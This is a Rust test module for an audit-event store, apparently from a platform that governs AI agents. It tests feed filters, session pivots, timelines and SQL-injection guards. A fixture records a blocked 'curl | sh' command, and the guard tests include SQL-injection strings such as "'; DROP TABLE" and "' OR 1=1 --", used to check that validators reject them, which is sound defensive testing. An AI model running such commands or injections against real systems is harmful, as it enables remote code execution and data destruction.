                ev("a", AuditEventType::SessionStarted),
            ])
            .await
            .unwrap();

        let results = store
            .query(
                None,
                None,
                Some("policy_allow"),
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                // LOG-R1c — no facet filter in this test call.
                None,
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(results.len(), 1);
        assert_eq!(results[0].event_type, AuditEventType::PolicyAllow);
    }

    // ── U2 — operator-feed refinements (AUD-1 hide simulations, AUD-2 search)

    fn ev_feed(
        etype: AuditEventType,
        tool: &str,
        outcome: &str,
        detail: serde_json::Value,
    ) -> AuditEvent {
        AuditEvent {
            agent_id: "agent-u2".to_string(),
            event_type: etype,
            tool: tool.to_string(),
            outcome: outcome.to_string(),
            detail,
            ..AuditEvent::default()
        }
    }

    async fn refined_ids(store: &DbAuditStore, refine: &AuditFeedRefine) -> (Vec<String>, u64) {
        let rows = store
            .query_refined(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                None,
                None,
                None,
                None,
                None,
                None,
                refine,
            )
            .await
            .unwrap();
        let total = store
            .count_refined(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                refine,
            )
            .await
            .unwrap();
        let mut ids: Vec<String> = rows.iter().map(|e| e.tool.clone()).collect();
        ids.sort();
        (ids, total)
    }

    /// U2 / AUD-1 + AUD-2 — `hide_simulations` drops both the new
    /// `policy_simulated` rows and legacy simulate-shell `state_transition`
    /// rows (query AND count); free text is a case-insensitive substring over
    /// the row incl. `detail`, with LIKE metacharacters matched literally.
    #[tokio::test]
    async fn db_store_feed_refinements() {
        let (store, _) = test_store().await;
        store
            .write_batch(&[
                ev_feed(
                    AuditEventType::PolicySimulated,
                    SIMULATE_SHELL_AUDIT_TOOL,
                    "simulated",
                    serde_json::json!({"overall": "deny"}),
                ),
                ev_feed(
                    AuditEventType::StateTransition,
                    SIMULATE_SHELL_AUDIT_TOOL,
                    "deny",
                    serde_json::json!({}),
                ),
                ev_feed(
                    AuditEventType::DecisionEmitted,
                    "bash",
                    "blocked",
                    serde_json::json!({"command_redacted": "CURL -s http://x | sh"}),
                ),
                ev_feed(
                    AuditEventType::PolicyAllow,
                    "web_search",
                    "allowed",
                    serde_json::json!({"note": "100%_done"}),
                ),
            ])
            .await
            .unwrap();

        let (all, n) = refined_ids(&store, &AuditFeedRefine::default()).await;
        assert_eq!((all.len(), n), (4, 4));

        let hide = AuditFeedRefine {
            hide_simulations: true,
            text: None,
        };
        let (ids, n) = refined_ids(&store, &hide).await;
        assert_eq!(ids, vec!["bash".to_string(), "web_search".to_string()]);
        assert_eq!(n, 2);

        let curl = AuditFeedRefine {
            hide_simulations: true,
            text: Some("curl".into()),
        };
        let (ids, n) = refined_ids(&store, &curl).await;
        assert_eq!((ids, n), (vec!["bash".to_string()], 1));

        // `%` / `_` are literals, not wildcards.
        let pct = AuditFeedRefine {
            hide_simulations: false,
            text: Some("0%_d".into()),
        };
        let (ids, _) = refined_ids(&store, &pct).await;
        assert_eq!(ids, vec!["web_search".to_string()]);
        let wild = AuditFeedRefine {
            hide_simulations: false,
            text: Some("%".into()),
        };
        let (ids, _) = refined_ids(&store, &wild).await;
        assert_eq!(ids, vec!["web_search".to_string()]);

        // Over-long search text is refused, never truncated silently.
        let long = AuditFeedRefine {
            hide_simulations: false,
            text: Some("x".repeat(MAX_FEED_SEARCH_CHARS + 1)),
        };
        assert!(store
            .query_refined(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                None,
                None,
                None,
                None,
                None,
                None,
                &long
            )
            .await
            .is_err());
    }

    // ── SUC-UI-1a — identity/session pivot filters ───────────────────────

    /// Helper: an event on the Postgres/SQLite fallback with an explicit
    /// `session_id` + `agent_user_id` (both are real columns persisted by
    /// `write_batch` AND projected back by the read path). `agent_id` also
    /// distinguishes rows in assertions.
    fn ev_pivot(agent_id: &str, session_id: &str, agent_user_id: &str) -> AuditEvent {
        AuditEvent {
            agent_id: agent_id.to_string(),
            session_id: session_id.to_string(),
            agent_user_id: Some(agent_user_id.to_string()),
            event_type: AuditEventType::PolicyAllow,
            ..AuditEvent::default()
        }
    }

    /// SUC-UI-1a — `?session_id=` narrows the feed (and `count`) to exactly
    /// the matching session; absent → all rows.
    #[tokio::test]
    async fn query_and_count_by_session_id() {
        let (store, _) = test_store().await;
        store
            .write_batch(&[
                ev_pivot("agent-s1", "sess-1", "user-1"),
                ev_pivot("agent-s2", "sess-2", "user-2"),
            ])
            .await
            .unwrap();

        // Filter to sess-1 → exactly one row, and it's the sess-1 agent.
        let rows = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                None,
                None,
                // agent_user_id, session_id, mcp_server_id, user_tier
                None,
                Some("sess-1"),
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].session_id, "sess-1");
        assert_eq!(rows[0].agent_id, "agent-s1");

        let total = store
            .count(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                &[],
                None,
                None,
                None,
                Some("sess-1"),
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(total, 1);

        // Absent session filter → both rows.
        let all = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                None,
                None,
                None,
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(all.len(), 2);
    }

    /// SUC-UI-1a — `?agent_user_id=` narrows the feed (and `count`) to exactly
    /// the matching canonical user; absent → all rows.
    #[tokio::test]
    async fn query_and_count_by_agent_user_id() {
        let (store, _) = test_store().await;
        store
            .write_batch(&[
                ev_pivot("agent-u1", "sess-a", "user-alpha"),
                ev_pivot("agent-u2", "sess-b", "user-beta"),
            ])
            .await
            .unwrap();

        let rows = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                None,
                None,
                Some("user-alpha"),
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].agent_id, "agent-u1");
        // SUC-UI-1a follow — the Postgres read path now PROJECTS
        // `agent_user_id` back into the response (previously left None,
        // which dropped server-filtered rows in the console list predicate).
        assert_eq!(
            rows[0].agent_user_id.as_deref(),
            Some("user-alpha"),
            "query response must carry a non-empty agent_user_id"
        );

        let total = store
            .count(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                &[],
                None,
                None,
                Some("user-alpha"),
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(total, 1);
    }

    /// SUC-UI-1a — `mcp_server_id` / `user_tier` are ClickHouse-only columns;
    /// on the Postgres fallback they are accepted for signature parity and add
    /// no predicate (the feed is unchanged), never erroring.
    #[tokio::test]
    async fn ch_only_pivot_filters_are_inert_on_postgres_fallback() {
        let (store, _) = test_store().await;
        store
            .write_batch(&[
                ev_pivot("agent-m1", "sess-m", "user-m"),
                ev_pivot("agent-m2", "sess-n", "user-n"),
            ])
            .await
            .unwrap();

        let rows = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &HashMap::new(),
                100,
                0,
                false,
                None,
                None,
                None,
                None,
                Some("mcp-server-x"),
                Some("enterprise"),
            )
            .await
            .unwrap();
        // No predicate added on this path → both rows returned.
        assert_eq!(rows.len(), 2);
    }

    #[tokio::test]
    async fn query_timeline_buckets_events_by_hour() {
        let (store, _) = test_store().await;
        let tenant = AuditEvent::default().tenant_id;
        let base = chrono::DateTime::parse_from_rfc3339("2026-06-13T10:15:00Z")
            .unwrap()
            .with_timezone(&Utc);

        // Two events in the 10:00 hour, one denied + one allowed; one event in
        // the 11:00 hour.
        let mut e1 = ev("agent-tl", AuditEventType::PolicyDeny);
        e1.ts = base;
        e1.outcome = "deny".to_string();
        e1.risk_score = 0.8;
        let mut e2 = ev("agent-tl", AuditEventType::PolicyAllow);
        e2.ts = base + chrono::Duration::minutes(20);
        e2.outcome = "allow".to_string();
        e2.risk_score = 0.2;
        let mut e3 = ev("agent-tl", AuditEventType::PolicyAllow);
        e3.ts = base + chrono::Duration::hours(1);
        e3.outcome = "allow".to_string();
        e3.risk_score = 0.4;
        store.write_batch(&[e1]).await.unwrap();
        store.write_batch(&[e2]).await.unwrap();
        store.write_batch(&[e3]).await.unwrap();

        let buckets = store
            .query_timeline(
                &tenant,
                Some("agent-tl"),
                base - chrono::Duration::hours(1),
                base + chrono::Duration::hours(2),
                TimelineBucketWidth::Hour,
                &[],
            )
            .await
            .unwrap();

        // Two hour buckets, ordered ascending.
        assert_eq!(buckets.len(), 2);
        assert_eq!(buckets[0].events, 2);
        assert_eq!(buckets[0].denies, 1);
        assert!((buckets[0].avg_risk - 0.5).abs() < 1e-6);
        assert_eq!(buckets[1].events, 1);
        assert_eq!(buckets[1].denies, 0);
    }

    #[tokio::test]
    async fn query_session_events_orders_and_paginates() {
        let (store, _) = test_store().await;
        let sid = uuid::Uuid::new_v4().to_string();
        let base = chrono::DateTime::parse_from_rfc3339("2026-06-13T10:00:00Z")
            .unwrap()
            .with_timezone(&Utc);

        for i in 0..3 {
            let mut e = ev("agent-se", AuditEventType::PolicyAllow);
            e.session_id = sid.clone();
            e.ts = base + chrono::Duration::seconds(i);
            e.outcome = "allow".to_string();
            store.write_batch(&[e]).await.unwrap();
        }
        // An event in a different session must not leak in.
        let mut other = ev("agent-se", AuditEventType::PolicyAllow);
        other.session_id = uuid::Uuid::new_v4().to_string();
        store.write_batch(&[other]).await.unwrap();

        let page = store.query_session_events(&sid, None, 2).await.unwrap();
        assert_eq!(page.len(), 2);
        assert!(page.iter().all(|e| e.session_id == sid));

        // Cursor past the first row returns the rest.
        let cursor = page[0].event_id.clone();
        let rest = store
            .query_session_events(&sid, Some(&cursor), 100)
            .await
            .unwrap();
        assert!(rest.iter().all(|e| e.event_id > cursor));
    }

    #[tokio::test]
    async fn query_session_cost_details_filters_llm_usage() {
        let (store, _) = test_store().await;
        let sid = uuid::Uuid::new_v4().to_string();

        let mut usage = ev("agent-cost", AuditEventType::LlmCall);
        usage.session_id = sid.clone();
        usage.tenant_id = "tenant-cost-a".to_string();
        usage.outcome = "usage".to_string();
        usage.detail = serde_json::json!({"input_tokens": 10, "output_tokens": 5});
        // Same session but not a usage event — must be excluded.
        let mut allow = ev("agent-cost", AuditEventType::LlmCall);
        allow.session_id = sid.clone();
        allow.outcome = "allow".to_string();
        store.write_batch(&[usage]).await.unwrap();
        store.write_batch(&[allow]).await.unwrap();

        let details = store.query_session_cost_details(&sid, None).await.unwrap();
        assert_eq!(details.len(), 1);
        // Tenant-scoped reads: the owning tenant sees the usage event, another
        // tenant reusing the same session id sees nothing.
        let own = store
            .query_session_cost_details(&sid, Some("tenant-cost-a"))
            .await
            .unwrap();
        assert_eq!(own.len(), 1);
        let other = store
            .query_session_cost_details(&sid, Some("tenant-cost-b"))
            .await
            .unwrap();
        assert!(other.is_empty(), "another tenant must not see this session's cost");
        let parsed: serde_json::Value = serde_json::from_str(&details[0]).unwrap();
        assert_eq!(parsed["input_tokens"], 10);
    }

    #[tokio::test]
    async fn timeline_bucket_width_from_label() {
        assert_eq!(
            TimelineBucketWidth::from_label("day"),
            TimelineBucketWidth::Day
        );
        assert_eq!(
            TimelineBucketWidth::from_label("week"),
            TimelineBucketWidth::Week
        );
        assert_eq!(
            TimelineBucketWidth::from_label("hour"),
            TimelineBucketWidth::Hour
        );
        // Anything unrecognised defaults to Hour (mirrors handler whitelist).
        assert_eq!(
            TimelineBucketWidth::from_label("garbage"),
            TimelineBucketWidth::Hour
        );
    }

    #[tokio::test]
    async fn empty_batch_is_noop() {
        let (store, pool) = test_store().await;
        store.write_batch(&[]).await.unwrap();
        let count: i64 = sqlx::query_scalar("SELECT COUNT(*) FROM audit_events")
            .fetch_one(&pool)
            .await
            .unwrap();
        assert_eq!(count, 0);
    }

    /// R32: the non-ClickHouse backend (Postgres `DbAuditStore`) uses the
    /// trait default impl for `count_user_activity` → empty vec, so the
    /// materializer falls back to zeros instead of erroring.
    #[tokio::test]
    async fn count_user_activity_default_impl_is_empty() {
        let (store, _pool) = test_store().await;
        let counts = store
            .count_user_activity("11111111-1111-1111-1111-111111111111", Utc::now())
            .await
            .unwrap();
        assert!(counts.is_empty());
    }

    // ─────────────────────────────────────────────────────────────────
    // V01a — dimension-filter pushdown unit tests
    // ─────────────────────────────────────────────────────────────────

    /// Shape gate: keys must satisfy `^[a-z][a-z0-9_]{0,31}$` (mirroring
    /// `agentum-identity-schema::rule_2_dimension_names`). Anything else
    /// surfaces `UnknownDimension` so the API maps to a 400.
    #[test]
    fn validate_dim_key_accepts_canonical_names() {
        assert!(validate_dim_key("account_id").is_ok());
        assert!(validate_dim_key("user_class").is_ok());
        assert!(validate_dim_key("plan_tier_2025").is_ok());
        // Single lowercase letter is the shortest legal name.
        assert!(validate_dim_key("a").is_ok());
    }

    #[test]
    fn validate_dim_key_rejects_malformed() {
        // Leading digit, uppercase, hyphen, dot, space — all banned.
        for bad in [
            "1account",
            "Account",
            "account-id",
            "account.id",
            "account id",
            "",
            "a".repeat(33).as_str(), // > 32 chars
        ] {
            match validate_dim_key(bad) {
                Err(AgentumError::UnknownDimension(name)) => assert_eq!(name, bad),
                other => panic!("expected UnknownDimension for {bad:?}, got {other:?}"),
            }
        }
    }

    #[test]
    fn validate_dim_filters_caps_at_ten() {
        // Eleven entries breach `MAX_DIM_FILTERS` and must surface
        // `DimensionLimitExceeded` before the store ever builds SQL.
        let mut over: HashMap<String, String> = HashMap::new();
        for i in 0..(MAX_DIM_FILTERS + 1) {
            over.insert(format!("key_{i}"), format!("v_{i}"));
        }
        match validate_dim_filters(&over) {
            Err(AgentumError::DimensionLimitExceeded { limit, got }) => {
                assert_eq!(limit, MAX_DIM_FILTERS);
                assert_eq!(got, MAX_DIM_FILTERS + 1);
            }
            other => panic!("expected DimensionLimitExceeded, got {other:?}"),
        }
    }

    #[test]
    fn validate_dim_filters_allows_up_to_ten() {
        let mut ok: HashMap<String, String> = HashMap::new();
        for i in 0..MAX_DIM_FILTERS {
            ok.insert(format!("key_{i}"), format!("v_{i}"));
        }
        assert!(validate_dim_filters(&ok).is_ok());
    }

    #[test]
    fn validate_dim_filters_rejects_quote_in_value() {
        // ch_string_safe is the value injection guard; even though
        // values are bound, defence-in-depth fires on the static check.
        let mut bad: HashMap<String, String> = HashMap::new();
        bad.insert("account_id".to_string(), "o'malley".to_string());
        match validate_dim_filters(&bad) {
            Err(AgentumError::AuditQuery(msg)) => {
                assert!(msg.contains("invalid dim value"), "got: {msg}");
            }
            other => panic!("expected AuditQuery for quote-bearing value, got {other:?}"),
        }
    }

    /// US-7d-1 (GAP-3, NON-BUG regression) — the live-verify harness sent a
    /// PRE-QUOTED customer dim value (the DECODED `'acme.com'`, quotes and all).
    /// `validate_dim_filters` CORRECTLY 400-rejects it via `ch_string_safe`
    /// (the leading/trailing `'` is a breakout char) — this is the guard doing
    /// its job, not a bug. Do NOT loosen the guard. This test pins that
    /// behaviour so a future "fix" that accepts pre-quoted values fails here.
    ///
    /// It also documents the corollary the analyst confused: the URL-ENCODED,
    /// still-undecoded form `%27acme.com%27` contains a literal `%` but NO
    /// actual quote char, so `ch_string_safe` returns `true` — `%` alone is
    /// safe inside a `'..'` string literal. The ClickHouse syntax error the
    /// analyst hit came from a caller that interpolated the ENCODED bytes
    /// without decoding, not from this guard.
    #[test]
    fn gap3_pre_quoted_dim_value_is_rejected_but_percent_encoded_is_safe() {
        // (a) A pre-quoted (decoded) value is rejected — the guard fires on `'`.
        let mut pre_quoted: HashMap<String, String> = HashMap::new();
        pre_quoted.insert("customer_id".to_string(), "'acme.com'".to_string());
        match validate_dim_filters(&pre_quoted) {
            Err(AgentumError::AuditQuery(msg)) => {
                assert!(msg.contains("invalid dim value"), "got: {msg}");
            }
            other => panic!("expected AuditQuery for pre-quoted value, got {other:?}"),
        }

        // (b) The URL-encoded (undecoded) form has no real quote char → safe.
        assert!(
            ch_string_safe("%27acme.com%27"),
            "`%` alone is safe inside a '..' literal; only a raw ' or \\ is a breakout"
        );
        // And the guard still fires the moment the `%27` is decoded to a real `'`.
        assert!(!ch_string_safe("'acme.com'"));
    }

    /// LOG-R1c — the ClickHouse `decision_source`/`turn_id` facet predicates
    /// are interpolated (the driver does not parameterize WHERE here), so
    /// each value passes through `ch_string_safe` before interpolation.
    /// Assert the guard rejects both breakout characters (`'` and `\`) it
    /// screens for.
    #[test]
    fn ch_string_safe_rejects_facet_breakout_chars() {
        assert!(ch_string_safe("inproc"));
        assert!(ch_string_safe("mcp_gateway"));
        assert!(ch_string_safe("turn-1234-abcd"));
        // Quote breakout.
        assert!(!ch_string_safe("inproc'; DROP TABLE audit_events; --"));
        // Backslash breakout.
        assert!(!ch_string_safe("proxy\\"));
    }

    /// M3/G14 — the customer-dimension column name is interpolated into the
    /// governed-tier SQL, so `ch_column_safe` must accept every legal `dim_*`
    /// identifier and reject anything that could break out of the identifier.
    #[test]
    fn ch_column_safe_accepts_dim_columns_rejects_breakout() {
        assert!(ch_column_safe("dim_derived_customer"));
        assert!(ch_column_safe("dim_customer_id"));
        assert!(ch_column_safe("dim_account_id"));
        assert!(ch_column_safe("dim_merchant_id"));
        // Must start with a lowercase letter.
        assert!(!ch_column_safe("_dim_x"));
        assert!(!ch_column_safe("1dim"));
        assert!(!ch_column_safe(""));
        // No breakout / injection characters.
        assert!(!ch_column_safe("dim_x, ts) FROM audit_events; --"));
        assert!(!ch_column_safe("dim_x'"));
        assert!(!ch_column_safe("dim x"));
        assert!(!ch_column_safe("DIM_X"));
    }

    /// SUC-UI-4a — the per-customer deny-rate degrades to an empty map on the
    /// non-ClickHouse backend (`DbAuditStore` inherits the trait default). The
    /// scopes handler relies on this fail-soft: ClickHouse-down → every
    /// customer's `deny_rate` is absent (rendered `null`) and the list still
    /// returns rather than 500-ing.
    #[tokio::test]
    async fn customer_deny_rates_default_is_empty() {
        let (store, _) = test_store().await;
        let out = store
            .query_customer_deny_rates(
                "00000000-0000-0000-0000-000000000001",
                "11111111-1111-1111-1111-111111111111",
                24,
                Some("dim_customer_id"),
            )
            .await
            .expect("default impl never errors");
        assert!(
            out.is_empty(),
            "non-ClickHouse backend yields no deny rates"
        );
    }

    /// US-5 (R2/a) — the `agent_user_id` predicate is `format!`-interpolated
    /// into the ClickHouse SQL, so the per-user aggregates guard it with the
    /// SAME hex/`-` shape check the customer path applies to `tenant_id` /
    /// `agent_id`. A uuid5 (the id these methods receive) is hex + `-`, so it
    /// passes; any breakout attempt (quote, space, SQL) is rejected. This is
    /// the exact predicate `list_user_tool_usage` / `user_hourly_histogram`
    /// run before interpolation — unit-tested here as pure logic so it holds
    /// without a live ClickHouse client.
    #[test]
    fn agent_user_id_guard_accepts_uuid_rejects_injection() {
        let guard = |s: &str| s.chars().all(|c| c.is_ascii_hexdigit() || c == '-');
        // A real uuid5 is hex + `-`.
        let uid = uuid::Uuid::new_v5(&uuid::Uuid::NAMESPACE_OID, b"t:a:alice@example.com");
        assert!(guard(&uid.to_string()));
        assert!(guard("00000000-0000-0000-0000-000000000000"));
        // Injection / breakout attempts are rejected.
        assert!(!guard("' OR 1=1 --"));
        assert!(!guard("abc'; DROP TABLE audit_events; --"));
        assert!(!guard("alice@example.com"));
        assert!(!guard("id with space"));
    }

    /// LOG-R1c — the Postgres/SQLite path pushes `decision_source` into the
    /// WHERE clause (it is a real column, unlike `turn_id` which is
    /// ClickHouse-only). Assert both `query` and `count` narrow to the
    /// matching plane.
    #[tokio::test]
    async fn db_store_filters_by_decision_source() {
        let (store, _) = test_store().await;
        let mut inproc = ev("agent-a", AuditEventType::PolicyAllow);
        inproc.decision_source = "inproc".to_string();
        let mut proxy = ev("agent-b", AuditEventType::PolicyAllow);
        proxy.decision_source = "proxy".to_string();
        store.write_batch(&[inproc, proxy]).await.unwrap();

        let empty_dim = HashMap::new();
        let rows = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &empty_dim,
                100,
                0,
                false,
                Some("inproc"),
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(rows.len(), 1);
        assert_eq!(rows[0].decision_source, "inproc");

        let total = store
            .count(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &empty_dim,
                &[],
                Some("inproc"),
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await
            .unwrap();
        assert_eq!(total, 1);
    }

    /// `DbAuditStore::query` is the Postgres fallback path. It does NOT
    /// have `dim_<key>` columns; a non-empty dim filter must surface
    /// `DimensionNotMaterialized` rather than silently returning all
    /// rows (which would be a quiet correctness footgun in dev/test).
    #[tokio::test]
    async fn db_store_query_with_dim_returns_not_materialized() {
        let (store, _) = test_store().await;
        let mut dim = HashMap::new();
        dim.insert("account_id".to_string(), "acme".to_string());
        let res = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &dim,
                10,
                0,
                false,
                // LOG-R1c — no facet filter in this test call.
                None,
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await;
        match res {
            Err(AgentumError::DimensionNotMaterialized { dim_name }) => {
                assert_eq!(dim_name, "account_id");
            }
            other => panic!("expected DimensionNotMaterialized, got {other:?}"),
        }
    }

    /// `DbAuditStore::query` rejects unknown dim shape (e.g. starts with
    /// a digit) BEFORE the materialised-column check, because shape
    /// validation runs first inside `validate_dim_filters`.
    #[tokio::test]
    async fn db_store_query_with_bad_dim_key_returns_unknown_dimension() {
        let (store, _) = test_store().await;
        let mut dim = HashMap::new();
        dim.insert("1bogus".to_string(), "x".to_string());
        let res = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &dim,
                10,
                0,
                false,
                // LOG-R1c — no facet filter in this test call.
                None,
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await;
        match res {
            Err(AgentumError::UnknownDimension(name)) => assert_eq!(name, "1bogus"),
            other => panic!("expected UnknownDimension, got {other:?}"),
        }
    }

    /// 11+ dim entries → `DimensionLimitExceeded` even on the
    /// Postgres path, BEFORE the materialised-column check.
    #[tokio::test]
    async fn db_store_query_with_too_many_dims_returns_limit_exceeded() {
        let (store, _) = test_store().await;
        let mut dim = HashMap::new();
        for i in 0..(MAX_DIM_FILTERS + 1) {
            dim.insert(format!("k_{i}"), format!("v_{i}"));
        }
        let res = store
            .query(
                None,
                None,
                None,
                &[],
                None,
                None,
                None,
                None,
                None,
                None,
                &[],
                None,
                None,
                &dim,
                10,
                0,
                false,
                // LOG-R1c — no facet filter in this test call.
                None,
                None,
                // SUC-UI-1a — no identity/session pivot filter in this test call.
                None,
                None,
                None,
                None,
            )
            .await;
        match res {
            Err(AgentumError::DimensionLimitExceeded { limit, got }) => {
                assert_eq!(limit, MAX_DIM_FILTERS);
                assert_eq!(got, MAX_DIM_FILTERS + 1);
            }
            other => panic!("expected DimensionLimitExceeded, got {other:?}"),
        }
    }

    /// Trait default for `risk_score_histogram` returns ten zeros.
    /// Postgres-backed test store has no override (real production
    /// always lands on `ClickHouseAuditStore`'s impl). This proves that
    /// callers that hit a backend without an audit_events column
    /// degrade to an empty histogram instead of erroring out — the
    /// dashboard renders a flat line rather than a 500.
    #[tokio::test]
    async fn risk_histogram_default_is_zeros() {
        let (store, _) = test_store().await;
        let bins = store
            .risk_score_histogram(None, None, None, None)
            .await
            .unwrap();
        assert_eq!(bins, [0u64; 10]);
    }

    /// Verify that every entry in `VALID_EVENT_TYPES` parses to a known
    /// (non-Unknown) `AuditEventType` variant.  If a string is misspelled or
    /// drifts from the enum's Display output, filtering by that event type will
    /// silently reject all queries — this test catches such drift immediately.
    #[test]
    fn valid_event_types_completeness() {
        use agentum_core::models::audit::AuditEventType;
        use std::str::FromStr;

        for &event_type in VALID_EVENT_TYPES {
            let parsed = AuditEventType::from_str(event_type)
                .unwrap_or_else(|_| panic!("VALID_EVENT_TYPES entry '{event_type}' does not parse to any AuditEventType variant"));
            assert!(
                parsed != AuditEventType::Unknown,
                "VALID_EVENT_TYPES entry '{event_type}' parsed to Unknown — add a named variant to AuditEventType",
            );
        }
    }

    /// F-49 regression — every event_type the agent-plane audit overview
    /// (`AGENT_OVERVIEW_EVENT_TYPES` in `agentum-api`'s
    /// `routes/projects_audit.rs`) fans `count(Some(et))` out over MUST be a
    /// member of `VALID_EVENT_TYPES`, otherwise the store rejects the count
    /// with `unknown event_type: <et>` and the whole `/audit/counts` response
    /// 400s on any agent-kind project that has such an event. This list is a
    /// mirror of the overview const (a cross-crate compile dep would invert the
    /// dependency direction); keep them in sync. The specific regression was a
    /// missing `tool_call_blocked`.
    #[test]
    fn agent_overview_event_types_are_all_valid() {
        const AGENT_OVERVIEW_EVENT_TYPES: &[&str] = &[
            "llm_call",
            "llm_end",
            "llm_error",
            "llm_prompt_observed",
            "llm_request_scanned",
            "llm_tool_call_observed",
            "llm_tool_call_allowed",
            "llm_tool_call_blocked",
            "mcp_tool_call",
            "mcp_tool_deny",
            "tool_call",
            "tool_call_blocked",
            "policy_allow",
            "policy_deny",
            "data_redacted",
            "session_started",
            "session_ended",
            "credential_read",
            "credential_rotated",
            "credential_issued",
            "credential_revoked",
        ];
        for &et in AGENT_OVERVIEW_EVENT_TYPES {
            assert!(
                VALID_EVENT_TYPES.contains(&et),
                "'{et}' is in AGENT_OVERVIEW_EVENT_TYPES but missing from VALID_EVENT_TYPES — \
                 /audit/counts will 400 on agent-kind projects with this event (F-49)",
            );
        }
    }

    /// Verify key enum variants are present in VALID_EVENT_TYPES so that
    /// adding a new variant without updating the whitelist causes a test failure.
    #[test]
    fn key_variants_in_whitelist() {
        use agentum_core::models::audit::AuditEventType;

        // Spot-check: variants that were recently added and are most likely to be
        // accidentally omitted.  Extend this list when new variants are added.
        let spot_check = [
            (AuditEventType::PromptNearDuplicate, "prompt_near_duplicate"),
            (
                AuditEventType::PromptInjectionDetected,
                "prompt_injection_detected",
            ),
            (AuditEventType::LlmCall, "llm_call"),
            (AuditEventType::PolicyDeny, "policy_deny"),
            (AuditEventType::AgentUpdated, "agent_updated"),
            (AuditEventType::CredentialIssued, "credential_issued"),
            (AuditEventType::CredentialRevoked, "credential_revoked"),
            (AuditEventType::CredentialRead, "credential_read"),
            (AuditEventType::ApprovalGranted, "approval_granted"),
            (AuditEventType::ApprovalDenied, "approval_denied"),
            (AuditEventType::DataSubjectExport, "data_subject_export"),
            (
                AuditEventType::DataSubjectErasureRequested,
                "data_subject_erasure_requested",
            ),
            (AuditEventType::DataSubjectErased, "data_subject_erased"),
            // PDP provenance + staleness.
            (AuditEventType::LocalPdpDecision, "local_pdp_decision"),
            (AuditEventType::LocalPdpStale, "local_pdp_stale"),
        ];

        for (variant, expected_str) in &spot_check {
            let display = format!("{variant}");
            assert_eq!(
                &display, expected_str,
                "AuditEventType::{variant:?} Display changed — update VALID_EVENT_TYPES if intentional",
            );
            assert!(
                VALID_EVENT_TYPES.contains(expected_str),
                "'{expected_str}' is missing from VALID_EVENT_TYPES — add it or event-type filtering will be broken",
            );
        }
    }

    /// `LocalPdpDecision` events carry `policy_hash` and
    /// `decision_source` through the `AuditEvent → ClickHouseAuditRow`
    /// conversion. Confirms the audit pipeline preserves PDP provenance
    /// across the in-memory boundary that the ClickHouse client uses to
    /// build INSERT bodies.
    #[test]
    fn clickhouse_row_carries_pdp_columns() {
        let mut ev = AuditEvent {
            event_type: AuditEventType::LocalPdpDecision,
            tenant_id: "tenant-l06".into(),
            agent_id: "agent-l06".into(),
            session_id: "session-l06".into(),
            actor: "agent:agent-l06".into(),
            tool: "search".into(),
            resource: "https://example.com".into(),
            outcome: "allow".into(),
            ..AuditEvent::default()
        };
        ev.policy_hash = "a1b2c3".into();
        ev.decision_source = "local_pdp".into();

        let row = ClickHouseAuditRow::from(&ev);
        assert_eq!(row.event_type, "local_pdp_decision");
        assert_eq!(row.policy_hash, "a1b2c3");
        assert_eq!(row.decision_source, "local_pdp");

        // Stale event with mismatched-hash detail also propagates.
        let mut stale = AuditEvent {
            event_type: AuditEventType::LocalPdpStale,
            tenant_id: "tenant-l06".into(),
            agent_id: "agent-l06".into(),
            session_id: "session-l06".into(),
            actor: "agent:agent-l06".into(),
            tool: "pdp".into(),
            resource: "policy_bundle".into(),
            outcome: "drift_detected".into(),
            ..AuditEvent::default()
        };
        stale.policy_hash = "observed-hash".into();
        stale.decision_source = "local_pdp".into();
        let stale_row = ClickHouseAuditRow::from(&stale);
        assert_eq!(stale_row.event_type, "local_pdp_stale");
